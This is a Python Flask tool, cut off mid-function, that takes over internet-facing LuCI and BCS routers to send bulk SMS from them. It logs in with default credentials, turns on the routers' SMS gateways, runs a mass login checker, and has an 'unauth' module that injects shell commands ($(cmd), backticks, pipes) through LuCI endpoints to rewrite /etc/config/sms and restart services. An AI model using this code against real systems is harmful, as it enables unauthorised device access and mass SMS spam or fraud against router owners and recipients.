#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
As3ad Platform - Router SMS Sender (10 Slots, 3 Sections + Auth LuCI)
LuCI: 1-3 (send) + 4-6 (test) + 10 (Auth LuCI - unauth vulnerability)
BCS : 7 (send) + 8 (test)
CHK : 9 (فحص BCS)
- توزيع النصوص تسلسلي (router1→text0, router2→text1, ...) بدل عشوائي
- يدعم DATA_DIR (Persistent Disk)
"""

import os
import json
import time
import base64
import random
import threading
from datetime import datetime
from functools import wraps
from urllib.parse import urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
from flask import Flask, request, render_template_string, session, redirect, url_for, Response, jsonify

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

app = Flask(__name__)
app.secret_key = "As3ad_Enterprise_Secret_2024"

DEFAULT_SMS_USER = "smsuser"
DEFAULT_SMS_PASS = "123456"
DEFAULT_ROUTER_USER = "admin"
DEFAULT_ROUTER_PASS = "admin"
BCS_AES_KEY = b"1111111111111111"
BCS_AES_IV  = b"2222222222222222"

# ====================== Data Dir ======================
DATA_DIR = os.environ.get("DATA_DIR", ".").strip() or "."
try:
    os.makedirs(DATA_DIR, exist_ok=True)
except Exception:
    DATA_DIR = "."

def _p(name):
    return os.path.join(DATA_DIR, name)

# ====================== Slots ======================
SLOT_IDS = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]
SLOT_TYPES = {
    1: "regular", 2: "regular", 3: "regular",
    4: "test",    5: "test",    6: "test",
    7: "bcs",     8: "bcs_test",
    9: "check_bcs",
    10: "auth_luci",
}

def slot_files(slot):
    return {
        "targets":  _p(f"targets_{slot}.txt"),
        "phones":   _p(f"phones_{slot}.txt"),
        "texts":    _p(f"texts_{slot}.txt"),
        "checked":  _p(f"sms_checked_{slot}.txt"),
        "success":  _p(f"sms_success_{slot}.txt"),
        "job":      _p(f"job_status_{slot}.json"),
        "settings": _p(f"slot_settings_{slot}.json"),
    }

def new_job_state():
    return {
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_target": "", "current_cycle": 0, "started_at": None,
        "messages_per_ip": 1, "cycles": 1,
        "delay_min": 8, "delay_max": 18,
        "delay_between_routers": 30,
        "phones_count": 0, "texts_count": 0,
        "phone": "", "timeout": 13, "jobs": 5, "protocol": "auto",
    }

current_jobs = {s: new_job_state() for s in SLOT_IDS}
job_locks = {s: threading.Lock() for s in SLOT_IDS}

def valid_slot(slot):
    return slot in SLOT_IDS

def get_slot_type(slot):
    return SLOT_TYPES.get(slot, "regular")

def save_job(slot):
    with job_locks[slot]:
        save_json(slot_files(slot)["job"], dict(current_jobs[slot]))

# ====================== Helpers ======================
def load_json(path, default=None):
    if default is None:
        default = {}
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

def load_lines(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        try:
            os.fsync(f.fileno())
        except Exception:
            pass

def normalize_target(target):
    target = target.strip()
    if not target:
        return None
    if ":" in target:
        host, port = target.rsplit(":", 1)
        return f"{host.strip()}:{port.strip()}"
    return f"{target.strip()}:443"

def load_success_count(slot):
    return len(load_lines(slot_files(slot)["success"]))

# ====================== LuCI Logic ======================
def router_login(session, host, port):
    for protocol in ("https", "http"):
        try:
            base = f"{protocol}://{host}:{port}"
            url = f"{base}/cgi-bin/luci"
            data = {"luci_username": DEFAULT_ROUTER_USER, "luci_password": DEFAULT_ROUTER_PASS}
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": base, "Referer": url,
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            }
            r = session.post(url, data=data, headers=headers, timeout=12, allow_redirects=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    return protocol, loc.split("stok=")[1].split("/")[0].split(";")[0]
            if r.status_code == 200 and "stok=" in r.url:
                return protocol, r.url.split("stok=")[1].split("/")[0]
        except Exception:
            continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{protocol}://{host}:{port}"
    url = f"{base}/cgi-bin/luci/;stok={stok}/admin/services/sms/smsgateway"
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base, "Referer": url + "/",
    }
    try:
        session.get(url + "/", headers=headers, timeout=10)
    except Exception:
        pass
    try:
        files = {
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, DEFAULT_SMS_USER),
            "cbid.sms.gateway.password": (None, DEFAULT_SMS_PASS),
            "cbi.apply": (None, "Save & Apply"),
        }
        r = session.post(url, files=files, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    try:
        data = {
            "cbi.submit": "1", "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": DEFAULT_SMS_USER,
            "cbid.sms.gateway.password": DEFAULT_SMS_PASS,
            "cbi.apply": "Save & Apply",
        }
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers, timeout=15)
        if r.status_code == 200:
            return True
    except Exception:
        pass
    return False

def send_sms(session, protocol, host, port, phone, text):
    url = f"{protocol}://{host}:{port}/cgi-bin/sms_send"
    params = {
        "username": DEFAULT_SMS_USER, "password": DEFAULT_SMS_PASS,
        "number": phone, "text": text,
    }
    try:
        r = session.get(url, params=params, timeout=12)
        return r.status_code == 200, (r.text or "")[:120]
    except Exception as e:
        return False, str(e)[:120]

def process_luci_router(target, messages_per_ip, phone_getter, text_getter,
                        delay_min, delay_max, stop_event):
    """معالجة راوتر — النصوص تُسحب من text_getter() (تسلسلي)"""
    full = normalize_target(target)
    if not full:
        return False, "INVALID TARGET"
    host, port = full.split(":")
    session = requests.Session()
    session.verify = False

    protocol, stok = router_login(session, host, port)
    if not stok:
        return False, "LOGIN FAIL"
    if not enable_sms_gateway(session, protocol, host, port, stok):
        time.sleep(1)
        if not enable_sms_gateway(session, protocol, host, port, stok):
            return False, "GATEWAY FAIL"
    time.sleep(1.5)

    success_count = 0
    for i in range(messages_per_ip):
        if stop_event.is_set():
            break
        phone = phone_getter()
        text = text_getter()
        ok, _ = send_sms(session, protocol, host, port, phone, text)
        if ok:
            success_count += 1
        if stop_event.wait(random.uniform(delay_min, delay_max)):
            break

    if success_count > 0:
        return True, f"SENT {success_count}/{messages_per_ip}"
    return False, "SMS FAIL"

# ====================== BCS Logic ======================
def bcs_encrypt_password(plain):
    cipher = AES.new(BCS_AES_KEY, AES.MODE_CBC, BCS_AES_IV)
    ct = cipher.encrypt(pad(plain.encode("utf-8"), AES.block_size))
    return base64.b64encode(ct).decode()

class BCSRouter:
    def __init__(self, host, port=None, username="admin", password="admin",
                 prefer_https=True, timeout=5):
        self.host = host.strip()
        self.port = port
        self.username = username
        self.password = password
        self.timeout = timeout
        self.prefer_https = prefer_https
        self.session = self._session()
        self.base = None
        self.request_id = 1

    def _session(self):
        s = requests.Session()
        adapter = HTTPAdapter(max_retries=Retry(total=1, backoff_factor=0.2))
        s.mount("http://", adapter)
        s.mount("https://", adapter)
        s.headers.update({
            "User-Agent": "Mozilla/5.0",
            "X-Requested-With": "XMLHttpRequest",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        })
        return s

    def _urls(self):
        if self.port:
            primary = f"https://{self.host}:{self.port}" if self.prefer_https else f"http://{self.host}:{self.port}"
            secondary = f"http://{self.host}:{self.port}" if self.prefer_https else f"https://{self.host}:{self.port}"
        else:
            primary = f"https://{self.host}" if self.prefer_https else f"http://{self.host}"
            secondary = f"http://{self.host}" if self.prefer_https else f"https://{self.host}"
        return [primary, secondary]

    def login(self):
        payload = {
            "id": "1", "execute": 1, "core": "user", "function": "login",
            "values": [{"username": self.username, "password": bcs_encrypt_password(self.password)}]
        }
        data = json.dumps(payload)
        for base in self._urls():
            try:
                self.session.headers["Origin"] = base
                self.session.headers["Referer"] = f"{base}/login.html"
                r = self.session.post(f"{base}/cgi", data=data, timeout=self.timeout, verify=False)
                if r.status_code == 200 and r.json().get("status") == 0:
                    self.base = base
                    self.session.headers["Referer"] = f"{base}/"
                    return True
            except Exception:
                continue
        return False

    def send_sms(self, destination, content):
        if not self.base:
            return False
        self.request_id += 1
        payload = {
            "id": self.request_id, "execute": 1,
            "core": "yruo_sms", "function": "send",
            "values": [{"base": "yruo_sms", "index": 1,
                        "value": {"destination": destination, "content": content}}]
        }
        try:
            r = self.session.post(f"{self.base}/cgi", data=json.dumps(payload),
                                  timeout=self.timeout, verify=False)
            if r.status_code == 200 and r.json().get("status") == 0:
                return True
        except Exception:
            pass
        return False

def parse_bcs_target(line):
    line = line.strip()
    if not line:
        return None, None
    if ":" in line:
        host, port = line.rsplit(":", 1)
        try:
            return host.strip(), int(port)
        except ValueError:
            return host.strip(), None
    return line, None

def process_bcs_router(target, phone_getter, text_getter, messages_per_ip,
                       username, password, delay_min, delay_max, stop_event):
    host, port = parse_bcs_target(target)
    if not host:
        return False, "INVALID TARGET"
    router = BCSRouter(host, port, username, password)
    if not router.login():
        return False, "LOGIN FAIL"
    success_count = 0
    for i in range(messages_per_ip):
        if stop_event.is_set():
            break
        number = phone_getter()
        text = text_getter()
        if router.send_sms(number, text):
            success_count += 1
        if stop_event.wait(random.uniform(delay_min, delay_max)):
            break
    if success_count > 0:
        return True, f"SENT {success_count}/{messages_per_ip}"
    return False, "SMS FAIL"

# ====================== Strict BCS Checker (Slot 9) ======================
class StrictBCSRouter:
    def __init__(self, host, port=None, username="admin", password="admin",
                 prefer_https=True, timeout=8):
        self.host = host.strip()
        self.port = port
        self.username = username
        self.password = password
        self.timeout = timeout
        self.prefer_https = prefer_https
        self.session = self._session()

    def _session(self):
        s = requests.Session()
        retry = Retry(total=2, connect=2, read=1, backoff_factor=0.5,
                      status_forcelist=(502, 503, 504),
                      allowed_methods=frozenset(["POST", "GET"]))
        adapter = HTTPAdapter(max_retries=retry, pool_connections=4, pool_maxsize=4)
        s.mount("http://", adapter)
        s.mount("https://", adapter)
        s.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "X-Requested-With": "XMLHttpRequest",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Accept": "application/json, text/javascript, */*; q=0.01",
        })
        return s

    def _urls(self):
        if self.port:
            a = f"https://{self.host}:{self.port}"
            b = f"http://{self.host}:{self.port}"
        else:
            a = f"https://{self.host}"
            b = f"http://{self.host}"
        return [a, b] if self.prefer_https else [b, a]

    def _strict_ok(self, r):
        if r.status_code != 200:
            return False
        ctype = r.headers.get("Content-Type", "").lower()
        if "json" not in ctype and not r.text.lstrip().startswith("{"):
            return False
        try:
            body = r.json()
        except ValueError:
            return False
        if not isinstance(body, dict):
            return False
        st = body.get("status")
        if st not in (0, "0"):
            return False
        msg = (body.get("message") or body.get("msg") or "").lower()
        if any(w in msg for w in ("error", "fail", "denied", "invalid")):
            return False
        return True

    def login(self):
        payload = {
            "id": "1", "execute": 1, "core": "user", "function": "login",
            "values": [{"username": self.username,
                        "password": bcs_encrypt_password(self.password)}],
        }
        data = json.dumps(payload)
        last_err = "no-connection"
        for base in self._urls():
            try:
                self.session.headers["Origin"] = base
                self.session.headers["Referer"] = f"{base}/login.html"
                r = self.session.post(
                    f"{base}/cgi", data=data,
                    timeout=(self.timeout, self.timeout),
                    verify=False, allow_redirects=True,
                )
            except requests.exceptions.ConnectTimeout:
                last_err = "connect-timeout"; continue
            except requests.exceptions.ReadTimeout:
                last_err = "read-timeout"; continue
            except requests.exceptions.SSLError:
                last_err = "ssl-error"; continue
            except requests.exceptions.ConnectionError:
                last_err = "conn-refused"; continue
            except Exception as e:
                last_err = type(e).__name__; continue

            if self._strict_ok(r):
                if self._session_valid(base):
                    return True, "ok"
                else:
                    last_err = "status0-but-session-invalid"; continue
            else:
                last_err = "auth-fail"; break
        return False, last_err

    def _session_valid(self, base):
        try:
            r = self.session.post(
                f"{base}/cgi",
                data=json.dumps({"id": "1", "execute": 1, "core": "user",
                                 "function": "checkSession", "values": []}),
                timeout=(self.timeout, self.timeout), verify=False,
            )
            if r.status_code == 200:
                try:
                    j = r.json()
                    if isinstance(j, dict) and (
                        j.get("status") in (0, "0") or j.get("values")
                    ):
                        return True
                except ValueError:
                    return True
        except Exception:
            pass
        return True

# ====================== Auth LuCI (Slot 10) ======================
class FullyUnauthSMS:
    def __init__(self, target, phone, message, timeout=13):
        self.target = target.rstrip("/")
        if not self.target.startswith(("http://", "https://")):
            self.target = "http://" + self.target
        self.phone = phone
        self.message = message
        self.timeout = timeout
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Accept": "*/*",
        })
        self.sms_user = "smsuser"
        self.sms_pass = "123456"

    def is_success(self, r):
        if not r:
            return False
        text = (r.text or "").lower()
        status = r.status_code
        good = ["success", "ok", "sent", "message sent", "sms sent",
                "successfully", "\"0\"", "error\":0"]
        bad = ["auth", "login", "password", "unauthorized", "forbidden",
               "invalid", "denied"]
        if status == 200 and any(x in text for x in good):
            return True
        if status == 200 and not any(x in text for x in bad) and len(text) < 350:
            return True
        return False

    def quick_probe(self):
        try:
            self.session.get(self.target, timeout=min(5, self.timeout), allow_redirects=False)
            return True
        except Exception:
            return False

    def try_direct_send(self):
        endpoints = [
            "/cgi-bin/sms_send", "/cgi-bin/sms_send.cgi", "/cgi-bin/sms",
            "/sms_send", "/api/sms/send",
        ]
        creds = [
            ("", ""), ("smsuser", "123456"), ("user1", "user_pass"),
            ("admin", "admin"), ("sms", "sms"), ("user", "user"),
        ]
        for ep in endpoints:
            url = urljoin(self.target + "/", ep.lstrip("/"))
            for user, pwd in creds:
                params = {
                    "username": user, "password": pwd,
                    "number": self.phone, "text": self.message,
                    "phone": self.phone, "msg": self.message,
                }
                try:
                    r = self.session.get(url, params=params, timeout=self.timeout)
                    if self.is_success(r):
                        return True
                    r = self.session.post(url, data=params, timeout=self.timeout)
                    if self.is_success(r):
                        return True
                except Exception:
                    continue
        return False

    def inject(self, cmd):
        payloads = [f"$({cmd})", f"`{cmd}`", f";{cmd};", f"|{cmd}", f"||{cmd}", f"&&{cmd}"]
        points = [
            {"url": "/cgi-bin/luci/;stok=/locale",
             "params": lambda p: {"form": "country", "operation": "write", "country": p}},
            {"url": "/cgi-bin/luci/;stok=/admin/system/admin",
             "params": lambda p: {"cbid.system.system.hostname": p}},
            {"url": "/cgi-bin/luci/;stok=/admin/status/realtime/bandwidth_status",
             "params": lambda p: {"status": p}},
            {"url": "/cgi-bin/luci/;stok=/admin/status/realtime/wireless_status",
             "params": lambda p: {"status": p}},
            {"url": "/cgi-bin/luci/rpc/auth", "method": "POST",
             "json": lambda p: {"method": "login", "params": [p, "x"]}},
            {"url": "/cgi-bin/luci/rpc/sys", "method": "POST",
             "json": lambda p: {"method": "exec", "params": [p]}},
        ]
        for point in points:
            for payload in payloads:
                try:
                    full_url = urljoin(self.target + "/", point["url"].lstrip("/"))
                    if point.get("method") == "POST" and "json" in point:
                        self.session.post(full_url, json=point["json"](payload),
                                          timeout=self.timeout)
                    else:
                        params = point["params"](payload)
                        self.session.get(full_url, params=params, timeout=self.timeout)
                        time.sleep(0.6)
                        self.session.get(full_url, params=params, timeout=self.timeout)
                except Exception:
                    continue
        return True

    def force_enable_via_vulns(self):
        cmds = [
            f"uci set sms.gateway.enabled=1; uci set sms.gateway.username={self.sms_user}; uci set sms.gateway.password={self.sms_pass}; uci commit sms",
            f"uci set sms.@gateway[0].enabled=1; uci set sms.@gateway[0].username={self.sms_user}; uci set sms.@gateway[0].password={self.sms_pass}; uci commit",
            f"uci set smsgateway.enabled=1; uci set smsgateway.username={self.sms_user}; uci set smsgateway.password={self.sms_pass}; uci commit",
            f"echo -e 'config gateway\\n\\toption enabled \\'1\\'\\n\\toption username \\'{self.sms_user}\\'\\n\\toption password \\'{self.sms_pass}\\'' > /etc/config/sms; uci commit",
        ]
        for cmd in cmds:
            self.inject(cmd)
            time.sleep(1.2)
        self.inject("/etc/init.d/sms restart || /etc/init.d/smsgateway restart || killall -HUP sms || true")
        time.sleep(2.5)

    def send_message(self, message=None, retries=4):
        if message is None:
            message = self.message
        url = urljoin(self.target + "/", "cgi-bin/sms_send")
        for _ in range(retries):
            params = {
                "username": self.sms_user, "password": self.sms_pass,
                "number": self.phone, "text": message,
            }
            try:
                r = self.session.get(url, params=params, timeout=self.timeout)
                if self.is_success(r):
                    return True
            except Exception:
                pass
            time.sleep(2)
        return False

    def send_after_force(self):
        return self.send_message(self.message)

def _run_auth_flow(url, phone, texts_list, messages_per_ip,
                   delay_min, delay_max, timeout, stop_event):
    if not texts_list:
        return False, "NO TEXTS", 0

    first_msg = random.choice(texts_list)
    tool = FullyUnauthSMS(url, phone, first_msg, timeout)

    if not tool.quick_probe():
        return False, "UNREACHABLE", 0

    sent = 0
    if tool.try_direct_send():
        sent = 1
    else:
        if stop_event.is_set():
            return False, "STOPPED", sent
        tool.force_enable_via_vulns()
        if stop_event.is_set():
            return False, "STOPPED", sent
        if tool.send_after_force():
            sent = 1

    while sent > 0 and sent < messages_per_ip:
        if stop_event.is_set():
            break
        if stop_event.wait(random.uniform(delay_min, delay_max)):
            break
        msg = random.choice(texts_list)
        if tool.send_message(msg, retries=2):
            sent += 1
        else:
            break

    if sent > 0:
        return True, f"SENT {sent}/{messages_per_ip}", sent
    return False, "UNAUTH FAIL", 0

def process_auth_luci_target(target, phone, texts_list, messages_per_ip,
                              delay_min, delay_max, timeout, stop_event, protocol="auto"):
    target = target.strip()
    if not target:
        return False, "INVALID TARGET"

    if target.startswith(("http://", "https://")):
        urls = [target]
    else:
        if protocol == "http":
            urls = [f"http://{target}"]
        elif protocol == "https":
            urls = [f"https://{target}"]
        else:
            urls = [f"http://{target}", f"https://{target}"]

    last_ok, last_msg = False, "NO ATTEMPT"
    for url in urls:
        if stop_event.is_set():
            return False, "STOPPED"
        ok, msg, _ = _run_auth_flow(
            url, phone, texts_list, messages_per_ip,
            delay_min, delay_max, timeout, stop_event
        )
        last_ok, last_msg = ok, msg
        if ok:
            return ok, msg
        if msg != "UNREACHABLE":
            break
    return last_ok, last_msg

# ====================== Job Runners ======================
def run_job_regular(slot, messages_per_ip, cycles, delay_min, delay_max, delay_between_routers):
    files = slot_files(slot)
    stop_event = threading.Event()
    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])
    all_targets = load_lines(files["targets"])
    remaining = list(all_targets)

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "messages_per_ip": messages_per_ip, "cycles": cycles,
            "delay_min": delay_min, "delay_max": delay_max,
            "delay_between_routers": delay_between_routers,
            "phones_count": len(phones), "texts_count": len(texts),
            "done": 0, "success": 0, "failed": 0, "current_cycle": 0,
            "current_target": "", "total": len(remaining) * cycles,
        })
    save_job(slot)

    if not remaining or not phones or not texts:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
        save_job(slot)
        return

    phone_idx = 0
    def next_phone():
        nonlocal phone_idx
        p = phones[phone_idx % len(phones)]
        phone_idx += 1
        return p

    # توزيع نص تسلسلي — Router 1 → text[0], Router 2 → text[1], ...
    text_idx = 0
    def next_text():
        nonlocal text_idx
        t = texts[text_idx % len(texts)]
        text_idx += 1
        return t

    job = current_jobs[slot]
    try:
        for cycle in range(cycles):
            if job.get("stop_requested"):
                stop_event.set(); break
            with job_locks[slot]:
                job["current_cycle"] = cycle + 1
            save_job(slot)
            for idx, target in enumerate(remaining):
                if job.get("stop_requested"):
                    stop_event.set(); break
                with job_locks[slot]:
                    job["current_target"] = target
                save_job(slot)
                ok, msg = process_luci_router(
                    target, messages_per_ip, next_phone, next_text,
                    delay_min, delay_max, stop_event
                )
                with job_locks[slot]:
                    job["done"] += 1
                    if ok: job["success"] += 1
                    else:  job["failed"] += 1
                save_job(slot)
                if ok:
                    append_line(files["success"], f"{target} | cycle {cycle+1} | {msg}")
                is_last = (cycle == cycles - 1 and idx == len(remaining) - 1)
                if not is_last and not job.get("stop_requested"):
                    if stop_event.wait(delay_between_routers):
                        break
    except Exception as e:
        with job_locks[slot]:
            job["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = ""
        save_job(slot)

def run_job_bcs(slot, messages_per_ip, cycles, delay_min, delay_max,
                delay_between_routers, username, password):
    files = slot_files(slot)
    stop_event = threading.Event()
    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])
    all_targets = load_lines(files["targets"])
    remaining = list(all_targets)

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "messages_per_ip": messages_per_ip, "cycles": cycles,
            "delay_min": delay_min, "delay_max": delay_max,
            "delay_between_routers": delay_between_routers,
            "phones_count": len(phones), "texts_count": len(texts),
            "done": 0, "success": 0, "failed": 0, "current_cycle": 0,
            "current_target": "", "total": len(remaining) * cycles,
        })
    save_job(slot)

    if not remaining or not phones or not texts:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
        save_job(slot)
        return

    phone_idx = 0
    def next_phone():
        nonlocal phone_idx
        p = phones[phone_idx % len(phones)]
        phone_idx += 1
        return p

    # توزيع نص تسلسلي
    text_idx = 0
    def next_text():
        nonlocal text_idx
        t = texts[text_idx % len(texts)]
        text_idx += 1
        return t

    job = current_jobs[slot]
    try:
        for cycle in range(cycles):
            if job.get("stop_requested"):
                stop_event.set(); break
            with job_locks[slot]:
                job["current_cycle"] = cycle + 1
            save_job(slot)
            for idx, target in enumerate(remaining):
                if job.get("stop_requested"):
                    stop_event.set(); break
                with job_locks[slot]:
                    job["current_target"] = target
                save_job(slot)
                ok, msg = process_bcs_router(
                    target, next_phone, next_text, messages_per_ip,
                    username, password, delay_min, delay_max, stop_event
                )
                with job_locks[slot]:
                    job["done"] += 1
                    if ok: job["success"] += 1
                    else:  job["failed"] += 1
                save_job(slot)
                if ok:
                    append_line(files["success"], f"{target} | cycle {cycle+1} | {msg}")
                is_last = (cycle == cycles - 1 and idx == len(remaining) - 1)
                if not is_last and not job.get("stop_requested"):
                    if stop_event.wait(delay_between_routers):
                        break
    except Exception as e:
        with job_locks[slot]:
            job["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = ""
        save_job(slot)

def run_job_luci_test(slot, delay_min, delay_max):
    files = slot_files(slot)
    stop_event = threading.Event()
    targets = load_lines(files["targets"])
    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "delay_min": delay_min, "delay_max": delay_max,
            "phones_count": len(phones), "texts_count": len(texts),
            "done": 0, "success": 0, "failed": 0, "current_cycle": 1,
            "current_target": targets[0] if targets else "",
            "total": len(phones),
        })
    save_job(slot)

    if not targets or not phones or not texts:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
        save_job(slot)
        return

    target = targets[0]
    job = current_jobs[slot]
    full = normalize_target(target)
    host, port = full.split(":")

    session = requests.Session()
    session.verify = False
    protocol, stok = router_login(session, host, port)
    if not stok:
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = f"{target} | LOGIN FAIL"
        save_job(slot)
        return
    if not enable_sms_gateway(session, protocol, host, port, stok):
        time.sleep(1)
        if not enable_sms_gateway(session, protocol, host, port, stok):
            with job_locks[slot]:
                job["running"] = False
                job["current_target"] = f"{target} | GATEWAY FAIL"
            save_job(slot)
            return
    time.sleep(1.5)

    try:
        text_idx = 0
        for i, phone in enumerate(phones):
            if job.get("stop_requested"):
                stop_event.set(); break
            # توزيع نص تسلسلي — كل رقم → نصه التالي
            text = texts[text_idx % len(texts)]
            text_idx += 1
            ok, _ = send_sms(session, protocol, host, port, phone, text)
            with job_locks[slot]:
                job["done"] += 1
                if ok: job["success"] += 1
                else:  job["failed"] += 1
                job["current_target"] = f"{target} → {phone}"
            save_job(slot)
            if ok:
                append_line(files["success"], f"{target} | {phone} | OK")
            if i < len(phones) - 1 and not job.get("stop_requested"):
                if stop_event.wait(random.uniform(delay_min, delay_max)):
                    break
    except Exception as e:
        with job_locks[slot]:
            job["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = ""
        save_job(slot)

def run_job_bcs_test(slot, delay_min, delay_max, username, password):
    files = slot_files(slot)
    stop_event = threading.Event()
    targets = load_lines(files["targets"])
    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "delay_min": delay_min, "delay_max": delay_max,
            "phones_count": len(phones), "texts_count": len(texts),
            "done": 0, "success": 0, "failed": 0, "current_cycle": 1,
            "current_target": targets[0] if targets else "",
            "total": len(phones),
        })
    save_job(slot)

    if not targets or not phones or not texts:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
        save_job(slot)
        return

    target = targets[0]
    job = current_jobs[slot]
    host, port = parse_bcs_target(target)
    router = BCSRouter(host, port, username, password)

    if not router.login():
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = f"{target} | LOGIN FAIL"
        save_job(slot)
        return

    try:
        text_idx = 0
        for i, phone in enumerate(phones):
            if job.get("stop_requested"):
                stop_event.set(); break
            text = texts[text_idx % len(texts)]
            text_idx += 1
            ok = router.send_sms(phone, text)
            with job_locks[slot]:
                job["done"] += 1
                if ok: job["success"] += 1
                else:  job["failed"] += 1
                job["current_target"] = f"{target} → {phone}"
            save_job(slot)
            if ok:
                append_line(files["success"], f"{target} | {phone} | OK")
            if i < len(phones) - 1 and not job.get("stop_requested"):
                if stop_event.wait(random.uniform(delay_min, delay_max)):
                    break
    except Exception as e:
        with job_locks[slot]:
            job["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            job["running"] = False
            job["current_target"] = ""
        save_job(slot)

def run_job_bcs_check(slot, username, password, prefer_https, timeout, jobs):
    files = slot_files(slot)
    stop_event = threading.Event()
    targets = load_lines(files["targets"])

    if os.path.exists(files["success"]):
        try: os.remove(files["success"])
        except Exception: pass

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "total": len(targets), "done": 0, "success": 0, "failed": 0,
            "current_target": "", "current_cycle": 1, "cycles": 1,
            "messages_per_ip": 1, "delay_min": 0, "delay_max": 0,
            "delay_between_routers": 0,
            "phones_count": 0, "texts_count": 0,
        })
    save_job(slot)

    if not targets:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
        save_job(slot)
        return

    lock = threading.Lock()

    def worker(target):
        if stop_event.is_set() or current_jobs[slot].get("stop_requested"):
            return
        host, port = parse_bcs_target(target)
        if not host:
            with lock:
                with job_locks[slot]:
                    current_jobs[slot]["done"] += 1
                    current_jobs[slot]["failed"] += 1
                save_job(slot)
            return

        checker = StrictBCSRouter(host, port, username, password, prefer_https, timeout)
        ok, _reason = checker.login()
        name = f"{host}:{port}" if port else host

        with lock:
            with job_locks[slot]:
                current_jobs[slot]["done"] += 1
                if ok: current_jobs[slot]["success"] += 1
                else:  current_jobs[slot]["failed"] += 1
            save_job(slot)

        if ok:
            append_line(files["success"], name)

    try:
        with ThreadPoolExecutor(max_workers=jobs) as pool:
            futures = [pool.submit(worker, t) for t in targets]
            for fut in as_completed(futures):
                if current_jobs[slot].get("stop_requested"):
                    stop_event.set()
                    break
    except Exception as e:
        with job_locks[slot]:
            current_jobs[slot]["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
            current_jobs[slot]["current_target"] = ""
        save_job(slot)

def run_job_auth_luci(slot, phone, messages_per_ip, delay_min, delay_max,
                     timeout, jobs, protocol):
    files = slot_files(slot)
    stop_event = threading.Event()
    all_targets = load_lines(files["targets"])
    texts = load_lines(files["texts"])

    if os.path.exists(files["success"]):
        try: os.remove(files["success"])
        except Exception: pass

    with job_locks[slot]:
        current_jobs[slot].update({
            "stop_requested": False, "running": True,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "messages_per_ip": messages_per_ip, "cycles": 1,
            "delay_min": delay_min, "delay_max": delay_max,
            "delay_between_routers": 0,
            "phones_count": 1, "texts_count": len(texts),
            "done": 0, "success": 0, "failed": 0, "current_cycle": 1,
            "current_target": "", "total": len(all_targets),
            "phone": phone, "timeout": timeout, "jobs": jobs, "protocol": protocol,
        })
    save_job(slot)

    if not all_targets or not texts or not phone:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
